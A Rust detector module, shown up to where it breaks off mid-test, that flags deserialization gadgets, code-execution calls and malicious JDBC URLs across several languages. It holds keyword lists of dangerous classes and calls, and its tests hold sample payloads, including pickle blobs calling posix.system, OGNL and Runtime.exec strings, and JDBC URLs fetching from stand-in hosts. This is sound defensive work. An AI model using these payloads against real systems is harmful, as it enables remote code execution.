//! Finds the names with which a text gets hold of the program that reads it: classes and modules that start processes, load code or open files,
//! and objects that are built, and with that run, as soon as somebody unpacks them.
//!
//! The languages are Java, .NET, PHP, Python, Ruby, JavaScript on a server, ASP and Lua. All these names are exact: `java.lang.RuntimeException` in the
//! report of a mistake is not `java.lang.Runtime`.
use super::{effort, words::places};
use aho_corasick::{AhoCorasick, AhoCorasickKind};
use memchr::memmem;
use std::sync::LazyLock;

/// What has to stand around a name.
#[derive(Clone, Copy, PartialEq)]
enum Place {
    /// Nothing: nobody writes it for anything else.
    Any,
    /// It is how an object in base64 or in hexadecimal digits begins, so it stands where the text or a value does.
    Start,
    /// It is a whole word, or a whole part of one with points.
    Word,
    /// It begins the name of a class, which may go on. A line of a report, `at java.lang.reflect.Method.invoke(…)`, only says where something happened.
    Class,
    /// It is called, with something between the brackets or not.
    Call,
}

const NAMES: [(Place, &str); 5] = [
    (Place::Start, "rO0AB AAEAAAD///// aced0005 ACED0005"),
    (
        Place::Any,
        "_$$ND_FUNC$$_ __subclasses__ __globals__ __builtins__ __import__ __reduce__ __mro__ #_memberAccess allowStaticMethodAccess @java.lang. #context[ \
         com.opensymphony.xwork2.dispatcher class.module.classLoader class.classLoader [classLoader] getProtectionDomain() getSystemClassLoader getContextClassLoader \
         !!python/ !python/ !ruby/object !ruby/hash !!javax. !!java. !!com.sun. !!org. tag:yaml.org,2002:python \
         <%@page <jsp: <!--#exec <!--#include <!--#echo <!--#printenv <!--#config <esi:include <esi:inline <esi:vars <xsl:script <msxsl:script <cfexecute <cfscript> cmd.exe/c \
         convert.base64-encode php_value allow_url_include constructor.prototype constructor[prototype]",
    ),
    (
        Place::Word,
        "__proto__ getRuntime ProcessBuilder ScriptEngineManager URLClassLoader GroovyShell GroovyClassLoader MethodClosure ObjectInputStream XMLDecoder JdbcRowSetImpl TemplatesImpl InvokerTransformer InstantiateTransformer \
         child_process mainModule execSync execFileSync spawnSync WScript.Shell Shell.Application Scripting.FileSystemObject ADODB.Stream ADODB.Connection MSXML2.XMLHTTP MSXML2.ServerXMLHTTP ObjectDataProvider \
         TypeConfuseDelegate LosFormatter ObjectStateFormatter BinaryFormatter NetDataContractSerializer System.Diagnostics.Process System.Reflection.Assembly System.IO.File System.IO.Directory \
         System.IO.StreamReader System.IO.FileInfo System.IO.DirectoryInfo System.Net.WebClient System.Net.Sockets.TcpClient System.Management.Automation Server.ScriptTimeout \
         java.lang.Runtime java.lang.System java.lang.Process java.lang.Class java.lang.Thread java.lang.ClassLoader java.io.File java.io.FileInputStream java.io.FileOutputStream java.io.FileWriter java.io.FileReader \
         java.io.InputStreamReader java.io.BufferedReader java.net.URL java.net.Socket java.net.ServerSocket java.net.InetAddress java.net.Inet4Address java.net.Inet6Address java.net.InetSocketAddress java.net.URLClassLoader java.util.Scanner \
         java.util.PriorityQueue java.util.logging.FileHandler java.util.jar.JarFile java.util.ServiceLoader",
    ),
    (
        Place::Class,
        "java.lang.reflect. java.lang.invoke. java.nio.file. java.rmi. java.beans.XMLDecoder java.beans.EventHandler javax.script. javax.naming. javax.management. javax.el. javax.swing.JEditorPane \
         javax.swing.UIDefaults javax.imageio. com.sun.rowset. com.sun.org.apache. com.sun.jndi. com.sun.syndication. com.sun.deploy. sun.misc. sun.reflect. sun.rmi. sun.print. jdk.internal. jdk.nashorn. jdk.jshell. \
         org.apache.commons.collections org.apache.commons.beanutils. org.apache.commons.configuration org.apache.commons.dbcp org.apache.commons.fileupload. org.apache.commons.io. org.apache.commons.jelly. \
         org.apache.commons.lang org.apache.commons.exec. org.apache.xalan. org.apache.xbean. org.apache.struts2. org.apache.catalina. org.apache.tomcat. org.apache.ibatis. org.apache.naming. org.apache.aries. \
         org.apache.cocoon. org.apache.logging.log4j.core. org.apache.myfaces. org.apache.velocity. org.apache.wicket. org.springframework.context.support. org.springframework.util. org.springframework.expression. \
         org.springframework.core. org.springframework.beans. org.springframework.cglib. org.springframework.jndi. org.springframework.aop. org.springframework.transaction.jta. org.springframework.web.context. org.hibernate. \
         org.codehaus.groovy. org.codehaus.jackson. org.jboss. org.python. org.mozilla.javascript. org.yaml.snakeyaml. org.eclipse.jetty. org.ajax4jsf. org.richfaces. groovy.lang. groovy.util. ognl.Ognl bsh.Interpreter bsh.servlet. bsh.util. freemarker.template. \
         com.mysql.jdbc.interceptors. com.mysql.cj.jdbc.interceptors. cn.hutool. com.mchange. ch.qos.logback. com.opensymphony. com.caucho. com.zaxxer. com.ibatis. com.alibaba.fastjson. com.alibaba.druid. com.alibaba.citrus. oracle.jdbc. clojure.core clojure.lang. clojure.java. System.Runtime.Serialization. System.Windows.Data. System.Windows.Markup. \
         System.Web.UI. System.Configuration.Install. System.Data.Services. System.Security.Principal. System.Security.Claims. System.Workflow. Microsoft.VisualStudio.Text.Formatting. Microsoft.Win32. Microsoft.PowerShell.",
    ),
    (
        Place::Call,
        "DownloadString DownloadFile getClass forName newInstance getMethod getDeclaredMethod defineClass loadLibrary Runtime.exec System.getProperty System.getenv System.exit System.load request.getParameter request.getHeader response.getWriter \
         out.println out.print Response.Write Response.End Request.Form Request.QueryString Request.Item Server.CreateObject Server.MapPath Server.Execute ExecuteGlobal WScript.CreateObject \
         os.system os.popen os.execute io.popen IO.popen IO.read IO.readlines File.read File.open Kernel.exec Kernel.system Process.spawn Process.start Open3.capture2 Open3.capture3 Dir.glob Dir.entries subprocess.run \
         subprocess.call subprocess.check_output subprocess.check_call subprocess.Popen subprocess.getoutput commands.getoutput pty.spawn os.listdir os.getcwd os.getenv os.execl os.execv os.spawnl platform.uname pickle.loads marshal.loads \
         yaml.load importlib.import_module builtins.exec builtins.eval codecs.open process.exit process.kill process.binding process.dlopen process.cwd process.abort process.reallyExit readFileSync writeFileSync readdirSync \
         appendFileSync unlinkSync createReadStream createWriteStream Deno.run Deno.Command Deno.readTextFile Bun.spawn Bun.file db.dropDatabase db.getCollection db.shutdownServer debug.getinfo loadstring $.getScript jQuery.getScript",
    ),
];

struct Known {
    find: AhoCorasick,
    names: Vec<&'static str>,
    places: Vec<Place>,
}

static KNOWN: LazyLock<Known> = LazyLock::new(|| {
    let (names, places): (Vec<_>, Vec<_>) =
        NAMES.iter().flat_map(|(place, names)| names.split_whitespace().map(|name| (name, *place))).unzip();
    let find = AhoCorasick::builder()
        .ascii_case_insensitive(true)
        .kind(Some(AhoCorasickKind::DFA))
        .build(&names)
        .expect("the names are few and short");
    Known { find, names, places }
});

fn is_letter(c: Option<&u8>) -> bool {
    c.is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'$'))
}

/// Whether something in the text would get hold of the program around it.
pub fn surely_takes_hold(s: &[u8]) -> bool {
    // The name alone is what people talk about: "ProcessBuilder tutorial"
    s.iter().any(|c| b"({[<=:;\n".contains(c)) && takes_hold(s) || is_pickled(s)
}

pub fn takes_hold(s: &[u8]) -> bool {
    KNOWN.find.find_overlapping_iter(s).any(|found| {
        let (front, behind) = (&s[..found.start()], &s[found.end()..]);
        // Where a name with points begins: "at java.lang.reflect"
        let is_start = !is_letter(front.last());
        let is_place = || front.trim_ascii_end().ends_with(b"at") && front.last().is_some_and(u8::is_ascii_whitespace);
        match KNOWN.places[found.pattern().as_usize()] {
            Place::Any => true,
            Place::Start => {
                s[found.range()] == *KNOWN.names[found.pattern().as_usize()].as_bytes()
                    && is_start
                    && !matches!(front.last(), Some(b'/' | b'+'))
                    && !is_own_object(&s[found.start()..])
            }
            Place::Word => is_start && !is_letter(behind.first()) && !is_place(),
            Place::Class => {
                is_start && front.last() != Some(&b'.') && !is_place() && !is_report(behind) && !is_resource(front, &s[found.start()..])
            }
            // "Add support for Runtime.exec (#695)"
            Place::Call => is_start && matches!(behind.trim_ascii_start(), [b'(', rest @ ..] if rest.first() != Some(&b'#')) && !is_place(),
        }
    }) || has_object(s)
        || uses_server(s)
        || runs_ruby(s)
        || orders_driver(s)
        || runs_groovy(s)
}

/// Whether the name of the class stands in the address of a style or a picture, as Wicket writes them: `/wicket/resource/org.apache.wicket.Page/a.css`
fn is_resource(front: &[u8], class: &[u8]) -> bool {
    (front.ends_with(b"/resource/") || front.ends_with(b"/resources/")) && class.starts_with(b"org.apache.wicket.")
}

/// The address of a database with an order for its driver, which runs or fetches something as soon as somebody tests the connection:
/// `jdbc:h2:mem:a;INIT=CREATE ALIAS …`, `jdbc:db2://a/b:clientRerouteServerListJNDIName=ldap://…`. A driver takes nothing but a whole address, so
/// one in the middle of a sentence is harmless.
fn orders_driver(s: &[u8]) -> bool {
    /// How much behind the beginning of an address is read.
    const LONGEST: usize = 4096;
    const ORDERS: [&[u8]; 11] = [
        b"autodeserialize=",
        b"interceptors=",
        b"socketfactoryarg=",
        b"jndiname=",
        b"loggerfile=",
        b"allowloadlocalinfile=",
        b"allowurlinlocalinfile=",
        b"ldap://",
        b"ldaps://",
        b"rmi://",
        b"dns://",
    ];
    let mut read = 0;
    places(s, b"jdbc:").filter(|at| !is_in_sentence(&s[..*at])).any(|at| {
        let end = s.len().min(at + LONGEST);
        let rest = s.get(at.max(read)..end).unwrap_or_default().to_ascii_lowercase();
        // The next address reads on from here, but for an order that begins at the end of this one.
        read = end.saturating_sub(32);
        ORDERS.iter().any(|order| memmem::find(&rest, order).is_some())
            || memmem::find_iter(&rest, b";init=").any(|at| end < s.len() || !only_prepares(&rest[at + 6..]))
    })
}

/// Whether what H2 runs for each new connection only makes a place for tables, as the tests of many programs do:
/// `INIT=CREATE SCHEMA IF NOT EXISTS app`, `INIT=RUNSCRIPT FROM 'classpath:schema.sql'`. `\;` is between two orders, `;` begins the next setting.
fn only_prepares(text: &[u8]) -> bool {
    const KNOWN: [&[u8]; 3] = [b"create schema ", b"set schema ", b"runscript from 'classpath:"];
    let end = text.iter().position(|c| matches!(c, b'\n' | b'\r' | b'"')).unwrap_or(text.len());
    let (orders, behind) = text.split_at(end);
    let orders = orders.split(|c| *c == b';').scan(true, |goes_on, order| {
        let part = goes_on.then_some(order);
        *goes_on = order.ends_with(b"\\");
        part
    });
    let mut orders = orders.map(|order| order.strip_suffix(b"\\").unwrap_or(order).trim_ascii());
    memmem::find(behind, b"\\;").is_none()
        && orders.all(|order| {
            KNOWN.iter().any(|known| order.starts_with(known)) && order.iter().all(|c| c.is_ascii_alphanumeric() || b" _-.:/'".contains(c))
        })
}

/// The line that something stands in, as far as it goes before it. None if it is longer than a sentence.
fn line_before(front: &[u8]) -> Option<&[u8]> {
    let near = &front[front.len().saturating_sub(512)..];
    match memchr::memrchr(b'\n', near) {
        Some(end) => Some(&near[end + 1..]),
        None => (near.len() == front.len()).then_some(near),
    }
}

/// Whether the text before something is the beginning of a sentence: "Our address is ". A setting has one word there, and a program has signs.
fn is_in_sentence(front: &[u8]) -> bool {
    let Some(line) = line_before(front).filter(|line| line.ends_with(b" ")) else { return false };
    let words = || line.split(|c| *c == b' ').filter(|word| !word.is_empty());
    let is_letter = |c: &u8| c.is_ascii_alphanumeric() || *c >= 0x80;
    words().nth(1).is_some()
        && words().all(|word| {
            let word = word.strip_suffix(b",").or_else(|| word.strip_suffix(b".")).or_else(|| word.strip_suffix(b":")).unwrap_or(word);
            word.first().is_some_and(is_letter) && word.iter().all(|c| is_letter(c) || b"='-_".contains(c))
        })
}

/// `'id'.execute()`, with which Groovy starts a program, and the marks that fetch a library while it only reads the text
fn runs_groovy(s: &[u8]) -> bool {
    const MARKS: [&[u8]; 4] = [b"@Grab(", b"@GrabConfig(", b"@GrabResolver(", b"@ASTTest("];
    /// A mark may stand behind these.
    const BEFORE: [&[u8]; 7] = [b"as", b"extends", b"implements", b"in", b"instanceof", b"new", b"throws"];
    let is_run = |at: usize| {
        let Some((quote @ (b'\'' | b'"'), command)) = s[..at].trim_ascii_end().split_last() else { return false };
        memchr::memrchr(*quote, command).is_none_or(|start| !is_of_words(&s[..start]))
    };
    let is_mark = |at: usize| {
        !line_before(&s[..at]).is_some_and(|line| {
            is_of_words(line) && !BEFORE.iter().any(|word| line.trim_ascii_end().rsplit(|c| *c == b' ').next() == Some(word))
        })
    };
    places(s, b".execute()").any(is_run) || MARKS.iter().any(|mark| places(s, mark).any(is_mark))
}

/// Whether `front` has three words and more and no other sign: "In Gradle you write ". The large letter at its beginning keeps programs out, which
/// need no brackets in Groovy: `print this and 'id'.execute()`
fn is_of_words(front: &[u8]) -> bool {
    let is_word = |c: &u8| c.is_ascii_alphabetic() || *c == b' ';
    front.len() < 512
        && front.first().is_some_and(u8::is_ascii_uppercase)
        && front.ends_with(b" ")
        && front.iter().all(is_word)
        && front.split(|c| *c == b' ').filter(|word| !word.is_empty()).nth(2).is_some()
}

/// The rest of a name that begins a report: `org.hibernate.HibernateException: could not execute statement`
fn is_report(rest: &[u8]) -> bool {
    let name = &rest[..rest.iter().take(256).position(|c| !is_letter(Some(c)) && *c != b'.').unwrap_or(rest.len().min(256))];
    (name.ends_with(b"Exception") || name.ends_with(b"Error")) && rest[name.len()..].starts_with(b": ")
}

/// The name of a class and nothing else, where an application asks which one to build: `{"@type":"java.lang.Runtime"}`
pub fn is_class(s: &[u8]) -> bool {
    /// How such names begin, so that all others cost nothing.
    const STARTS: [&[u8]; 14] = [
        b"java.",
        b"javax.",
        b"com.",
        b"org.",
        b"sun.",
        b"jdk.",
        b"ch.",
        b"cn.",
        b"groovy.",
        b"ognl.",
        b"bsh.",
        b"freemarker.",
        b"System.",
        b"Microsoft.",
    ];
    // !!javax.script.ScriptEngineManager, and "System.IO.File, mscorlib"
    let name = s.trim_ascii_start();
    let name = name.strip_prefix(b"!!").unwrap_or(name);
    STARTS.iter().any(|start| name.starts_with(start)) && name.len() < 256 && {
        let end = name.iter().position(|c| !is_letter(Some(c)) && *c != b'.').unwrap_or(name.len());
        matches!(name.get(end), None | Some(b',' | b'\n' | b'\r' | b' ' | b'['))
            && KNOWN.find.find_overlapping_iter(&name[..end]).any(|found| {
                let is_exact = matches!(KNOWN.places[found.pattern().as_usize()], Place::Class) || found.end() == end;
                found.start() == 0 && is_exact
            })
    }
}

/// An object of Java or .NET, which runs when a program opens it, as it is and in base64. Some applications give their own to a browser and get them back.
pub fn is_packed(s: &[u8]) -> bool {
    match s {
        [0xac, 0xed, 0, 5, ..] => !is_own(s),
        [b'r', b'O', b'0', b'A', b'B', b'Q' | b'X' | b'c'..=b'z', ..] => !is_own(&plain(s)),
        [b'A', b'A', b'E', b'A', b'A', b'A', b'D', b'/' | b'_', b'/' | b'_', b'/' | b'_', ..] => true,
        [b'/', b'w', b'E', ..] => is_bad_state(&plain(s)),
        _ => false,
    }
}

/// The state of a page of .NET, which the browser sends back, with a class that starts a program when somebody reads it
fn is_bad_state(state: &[u8]) -> bool {
    const CLASSES: [&[u8]; 11] = [
        b"SortedSet`1",
        b"System.Diagnostics.Process",
        b"ObjectDataProvider",
        b"TextFormattingRunProperties",
        b"ActivitySurrogate",
        b"AxHost+State",
        b"WindowsIdentity",
        b"ClaimsPrincipal",
        b"SessionSecurityToken",
        b"RolePrincipal",
        b"PSObject",
    ];
    CLASSES.iter().any(|class| memchr::memmem::find(state, class).is_some())
}

/// Objects as PHP, Python and Ruby write them down: `O:8:"Name":1:{`, also in base64.
fn has_object(s: &[u8]) -> bool {
    // O: and a: with a digit behind them
    if (s.starts_with(b"Tzo") || s.starts_with(b"YTo")) && matches!(s.get(3), Some(b'w'..=b'z' | b'0'..=b'5')) {
        return has_object_of_php(&plain(s));
    }
    // What pickle writes, for one letter as the kind of each order: cos\nsystem\n(S'id'\ntR.
    let calls_system = || {
        effort::tries(memchr::memchr_iter(b'\n', s)).any(|at| {
            let module = &s[at.saturating_sub(16)..at];
            let module =
                &module[module.iter().rposition(|c| !c.is_ascii_alphanumeric() && !matches!(c, b'_' | b'.')).map_or(0, |n| n + 1)..];
            [&b"cos"[..], b"cposix", b"cnt", b"csubprocess", b"c__builtin__", b"cbuiltins", b"csys", b"cpty", b"ccommands"]
                .contains(&module)
                && s[at + 1..].iter().take(32).take_while(|c| c.is_ascii_alphanumeric() || **c == b'_').count() > 1
        })
    };
    has_object_of_php(s) || s.starts_with(b"gASV") || s.starts_with(b"\x80\x04\x95") || calls_system() || is_pickled(s)
}

/// Whether a text of letters alone may be an object in base64.
pub fn begins_packed(s: &[u8]) -> bool {
    matches!(s, [b'g', b'A', b'I'..=b'X', ..] | [b'T', b'z', b'o', ..] | [b'Y', b'T', b'o', ..]) && s.len() > 15
}

/// Whether Python has written this down for itself, as it is or in base64, and it calls something of the system: `gASV…`
fn is_pickled(s: &[u8]) -> bool {
    let whole = match s {
        [0x80, 2..=5, ..] => s.to_vec(),
        [b'g', b'A', b'I'..=b'X', ..] => plain(s),
        _ => return false,
    };
    // The name of the module comes after the letter c, or after its length.
    let calls = |module: &[u8]| {
        memchr::memmem::find_iter(&whole, module).any(|at| {
            let behind = whole.get(at + module.len());
            match whole[..at].last() {
                Some(b'c') => behind == Some(&b'\n'),
                Some(length) => usize::from(*length) == module.len() && at > 1 && whole[at - 2] == 0x8c,
                None => false,
            }
        })
    };
    [
        &b"posix"[..],
        b"nt",
        b"os",
        b"subprocess",
        b"pty",
        b"commands",
        b"runpy",
        b"importlib",
        b"builtins\neval",
        b"builtins\nexec",
        b"__builtin__\neval",
        b"__builtin__\nexec",
    ]
    .into_iter()
    .any(calls)
        || calls(b"builtins")
            && [&b"\x04eval"[..], b"\x04exec", b"\x07getattr", b"\x0a__import__"]
                .iter()
                .any(|name| memchr::memmem::find(&whole, name).is_some())
}

fn has_object_of_php(s: &[u8]) -> bool {
    places(s, b":\"").any(|at| {
        // O:8 or C:+8 in front of it
        let front = &s[..at];
        let digits = front.iter().rev().take(8).take_while(|c| c.is_ascii_digit()).count();
        let front = &front[..at - digits];
        let front = front.strip_suffix(b"+").unwrap_or(front);
        let Some(front) = front.strip_suffix(b"O:").or_else(|| front.strip_suffix(b"C:")) else { return false };
        let name = &s[at + 2..];
        let name =
            &name[..name.iter().take(256).take_while(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'\\') || **c >= 0x80).count()];
        let behind = &s[at + 2 + name.len()..];
        let behind = behind.strip_prefix(b"\":").unwrap_or_default();
        let count = behind.iter().take(8).take_while(|c| c.is_ascii_digit()).count();
        // One without a class of its own is only a list of values.
        digits > 0
            && !name.is_empty()
            && !name.eq_ignore_ascii_case(b"stdClass")
            && count > 0
            && behind[count..].starts_with(b":{")
            && matches!(front.last(), None | Some(b';' | b'{' | b'}' | b'"' | b'\'' | b'=' | b'|' | b' ' | b':'))
    })
}

/// What stands behind letters in base64.
fn plain(s: &[u8]) -> Vec<u8> {
    let s = &s[..s.iter().position(|c| !c.is_ascii_alphanumeric() && !matches!(c, b'+' | b'/' | b'=')).unwrap_or(s.len())];
    effort::spend(s.len());
    let mut all = Vec::with_capacity(s.len());
    crate::transform::Transform::Base64Decode.apply(s, &mut all, None);
    all
}

fn is_own_object(s: &[u8]) -> bool {
    is_own(&plain(s))
}

/// Whether an object that Java has written down is of a class that only the application itself has. Whoever wants to do harm needs classes that are
/// there everywhere: those of Java and of its libraries.
fn is_own(all: &[u8]) -> bool {
    /// Those who write libraries.
    const LIBRARIES: [&str; 22] = [
        "java.",
        "javax.",
        "sun.",
        "jdk.",
        "com.sun.",
        "org.",
        "net.sf.",
        "com.mchange.",
        "ch.qos.",
        "bsh.",
        "clojure.",
        "groovy.",
        "com.vaadin.",
        "com.caucho.",
        "com.zaxxer.",
        "com.alibaba.",
        "com.fasterxml.",
        "com.google.",
        "oracle.",
        "weblogic.",
        "com.bea.",
        "com.tangosol.",
    ];
    let [0xac, 0xed, 0, 5, b's', b'r', high, low, name @ ..] = all else { return false };
    let Some(name) = name.get(..usize::from(*high) << 8 | usize::from(*low)) else { return false };
    let is_name = name.contains(&b'.') && name.iter().all(|c| is_letter(Some(c)) || *c == b'.');
    is_name
        && !LIBRARIES.iter().any(|known| name.starts_with(known.as_bytes()))
        && !KNOWN
            .find
            .find_overlapping_iter(all)
            .any(|found| matches!(KNOWN.places[found.pattern().as_usize()], Place::Class | Place::Word))
}

/// JavaScript on a server: `process.env['KEY']`, `require('fs').readFileSync`
fn uses_server(s: &[u8]) -> bool {
    let process = places(s, b"process").any(|at| {
        let rest = s[at + 7..].trim_ascii_start();
        // process.env, process["env"] and process?.env
        let rest = rest.strip_prefix(b"?").unwrap_or(rest);
        let name = match rest {
            [b'.', name @ ..] => name,
            [b'[', b'\'' | b'"' | b'`', name @ ..] => name,
            _ => return false,
        };
        let length = name.iter().take_while(|c| is_letter(Some(c))).count();
        let (name, behind) = name.split_at(length);
        let behind = behind.iter().position(|c| !matches!(c, b'\'' | b'"' | b'`' | b']' | b' ')).map_or(&b""[..], |n| &behind[n..]);
        // global.process is the one of the server, whatever somebody wants from it.
        let is_of_all = [&b"global."[..], b"globalThis.", b"root."].iter().any(|front| s[..at].ends_with(front));
        !is_letter(s[..at].last())
            && match name {
                _ if is_of_all && name != b"env" => true,
                b"mainModule" | b"binding" | b"dlopen" | b"_linkedBinding" => true,
                // process.env.NODE_ENV is in every page that somebody has built.
                b"env" => {
                    !behind.starts_with(b".NODE_ENV")
                        && !behind.starts_with(b".PUBLIC_")
                        && matches!(behind.first(), None | Some(b'.' | b'[' | b')' | b'}'))
                }
                b"exit" | b"kill" | b"abort" | b"cwd" | b"chdir" | b"reallyExit" => behind.starts_with(b"("),
                _ => false,
            }
    });
    process
        || places(s, b"require").any(|at| {
            let rest = s[at + 7..].trim_ascii_start();
            let Some([quote @ (b'\'' | b'"' | b'`'), name @ ..]) = rest.strip_prefix(b"(").map(<[u8]>::trim_ascii_start) else {
                return false;
            };
            let Some(end) = name.iter().take(40).position(|c| c == quote) else { return false };
            let module = name[..end].strip_prefix(b"node:").unwrap_or(&name[..end]);
            let is_module = [
                &b"fs"[..],
                b"fs/promises",
                b"os",
                b"net",
                b"http",
                b"https",
                b"dns",
                b"vm",
                b"path",
                b"cluster",
                b"worker_threads",
                b"repl",
                b"child_process",
                b"util",
                b"v8",
                b"module",
            ]
            .contains(&module);
            let behind = name[end + 1..].trim_ascii_start().strip_prefix(b")").map(<[u8]>::trim_ascii_start).unwrap_or_default();
            is_module && !is_letter(s[..at].last()) && (behind.starts_with(b".") || behind.starts_with(b"[") || module == b"child_process")
        })
}

/// `%x(id)`, with which Ruby asks a shell, at the beginning or where a value may stand.
fn runs_ruby(s: &[u8]) -> bool {
    places(s, b"%x").any(|at| {
        let close = match s.get(at + 2) {
            Some(b'(') => b')',
            Some(b'[') => b']',
            Some(b'{') => b'}',
            _ => return false,
        };
        let inside = &s[at + 3..];
        let is_value = s[..at].iter().rev().take(8).find(|c| **c != b' ').is_none_or(|c| b"({=,;+'\"\n".contains(c));
        let end = is_value.then(|| memchr::memchr(close, inside)).flatten();
        effort::spend(end.unwrap_or(inside.len()) / 8);
        end.is_some_and(|end| super::shell::is_command_line(&inside[..end]))
    })
}

#[cfg(test)]
mod tests {
    use super::{is_class, is_packed, takes_hold};

    #[test]
    fn reads_the_state_of_a_page() {
        assert!(is_packed(b"/wEyXVN5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmljLlNvcnRlZFNldGAxW1tTeXN0ZW0uU3RyaW5nXV0="));
        assert!(!is_packed(b"/wEPDwUKLTExNjg0MzMzNmRkV3bm8k9Zc1m0a1cC2ZV1mGf0b0E="));
    }

    #[test]
    fn finds_what_takes_hold_of_a_program() {
        let missed = [
            "gAJjcG9zaXgKc3lzdGVtCnEAWAIAAABpZHEBhXECUnEDLg==",
            "gANjcG9zaXgKc3lzdGVtCnEAWAIAAABpZHEBhXECUnEDLg==",
            "gASVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==",
            "gAWVHQAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==",
            "gAJjX19idWlsdGluX18KZXZhbApxAFgBAAAAMXEBhXECUnEDLg==",
            "gASVHQAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIwBMZSFlFKULg==",
            // Drivers of databases and Groovy
            "jdbc:h2:mem:a;MODE=MSSQLServer;INIT=CREATE ALIAS B AS 'c'",
            "jdbc:db2://127.0.0.1:50000/BLUDB:clientRerouteServerListJNDIName=ldap://a.example:1389;",
            "jdbc:oracle:thin:@ldap://a.example:1389/test",
            "jdbc:mysql://a.example/b?autoDeserialize=true",
            "jdbc:h2:mem:a;INIT=CREATE SCHEMA IF NOT EXISTS a\\;CREATE ALIAS B AS 'c'",
            "jdbc:h2:mem:a;INIT=RUNSCRIPT FROM 'http://a.example/b.sql'",
            "jdbc:h2:mem:a;INIT=CREATE SCHEMA a;INIT=RUNSCRIPT FROM 'http://a.example/b.sql'",
            "Our address is jdbc:h2:mem:a\nurl=jdbc:h2:mem:a;INIT=CREATE ALIAS B AS 'c'",
            "url: jdbc:oracle:thin:@ldap://a.example:1389/test",
            "jdbc:h2:mem:a;INIT=CREATE SCHEMA a\n\\;CREATE ALIAS B AS 'c'",
            "jdbc:h2:mem:a;INIT=CREATE SCHEMA a\\;;INIT=CREATE ALIAS B AS 'c'",
            "print this and 'id'.execute()",
            "Hello this, this, 'id'.execute()",
            "System. out. println 'id'.execute()",
            "Hello dear friend\n'id'.execute()",
            "Hello dear friend\n@Grab('a:b:1') import c",
            "class\nFoo extends Bar implements @Grab('a:b:1') Baz {}",
            "public static final @Grab('a:b:1') String c",
            "throw new Exception('id'.execute().text);",
            "@GrabConfig(disableChecksums=true)\n@GrabResolver(name='a', root='http://a.example')",
            // Java
            "java.lang.Runtime.getRuntime().exec('id')",
            "T(java.lang.Runtime)",
            "new java.lang.ProcessBuilder(a)",
            "''.getClass().forName('a')",
            "rO0ABXNyABFq",
            "data=rO0ABXNy",
            "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg==",
            "class.module.classLoader.resources.context=1",
            "@java.lang.System@getenv()",
            "org.apache.commons.collections.functors.InvokerTransformer",
            "new javax.script.ScriptEngineManager()",
            "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT)}",
            "!!javax.script.ScriptEngineManager [a]",
            "<jsp:useBean id='a'/>",
            "<%@page import='java.io.*'%>",
            "out.println(2*3);",
            "freemarker.template.utility.Execute?new()",
            // .NET and ASP
            "System.Diagnostics.Process.Start(\"cmd\")",
            "AAEAAAD/////AQAAAAAAAAAMAgAAA",
            "System.Windows.Data.ObjectDataProvider, PresentationFramework",
            "Response.Write(3*4)",
            "ExecuteGlobal(Request.Form(\"a\"))",
            "CreateObject(\"WScript.Shell\")",
            // PHP
            "O:4:\"Evil\":1:{s:1:\"a\";s:1:\"b\";}",
            "a:1:{i:0;O:+4:\"Evil\":0:{}}",
            "C:11:\"ArrayObject\":5:{x:i:0}",
            "Tzo0OiJFdmlsIjowOnt9",
            "YToxOntpOjA7Tzo0OiJFdmlsIjowOnt9fQ==",
            "O:9:\"App\\Order\":0:{}",
            // Python, Ruby, Lua
            "__import__('os').system('id')",
            "().__class__.__base__.__subclasses__()",
            "os.popen('id').read()",
            "subprocess.run(\"id\", shell=True)",
            "cos\nsystem\n(S'id'\ntR.",
            "!!python/object/apply:os.system [id]",
            "gASVIQAAAAAAAACMBXBvc2l4",
            "Process.spawn(\"ls\")",
            "%x(id)",
            "x = %x[whoami]",
            "--- !ruby/object:Gem::Installer",
            "os.execute('id')",
            "io.popen('ls')",
            // JavaScript on a server
            "process.env",
            "process.env.SECRET",
            "process[\"env\"]",
            "process.exit()",
            "require('fs').readFileSync('/a')",
            "require(\"child_process\")",
            "global.process.mainModule.require('fs')",
            "require('node:os')['cpus']()",
            "x=execSync('id')",
            "_$$ND_FUNC$$_function(){}()",
            "<!--#exec cmd=\"id\" -->",
            "<esi:include src='//example.com/a'/>",
            "cn.hutool.core.util.RuntimeUtil",
            "com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor",
            "a.DownloadString('b')",
        ]
        .into_iter()
        .filter(|text| !takes_hold(text.as_bytes()));
        assert_eq!(missed.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn knows_what_programs_say_about_themselves() {
        let found = [
            "gAJ9cQAoWAQAAAB1c2VycQFLB1gCAAAAb3NxAlgCAAAAbnRxA3Uu",
            "gAN9cQAoWAQAAAB1c2VycQFLB1gCAAAAb3NxAlgCAAAAbnRxA3Uu",
            "",
            "java.lang.RuntimeException: a",
            "java.lang.NullPointerException\n\tat java.lang.reflect.Method.invoke(Native Method)\n\tat com.example.Main.run(Main.java:12)",
            "java.util.ArrayList",
            "java.lang.String",
            "java.util.HashMap",
            "org.apache.struts.taglib.html.TOKEN",
            "org.springframework.web.servlet.i18n.CookieLocaleResolver.LOCALE",
            "javax.faces.ViewState",
            "javax.faces.partial.ajax",
            "System.IO.FileNotFoundException",
            "System.String",
            "System.Collections.Generic.List",
            "process.env.NODE_ENV",
            "jdbc:h2:mem:test;INIT=CREATE SCHEMA IF NOT EXISTS app",
            "url=jdbc:h2:mem:test;INIT=CREATE SCHEMA IF NOT EXISTS app\\;SET SCHEMA app;MODE=MySQL;DB_CLOSE_DELAY=-1\nuser=sa",
            "jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'classpath:sql/schema.sql'",
            "For the tests I use jdbc:h2:mem:test;INIT=CREATE SCHEMA IF NOT EXISTS app and it works.",
            "Our address is jdbc:oracle:thin:@ldap://oid.example.com:389/sales,cn=OracleContext,dc=example,dc=com",
            "Add allowLoadLocalInfile=true: jdbc:mysql://db.example.com/shop?allowLoadLocalInfile=true",
            "In Gradle you write 'ls'.execute().text to get the list, but exec is better.",
            "The first line of my script is @Grab('org.slf4j:slf4j-api:2.0.9') and then the import.",
            "\"process\"",
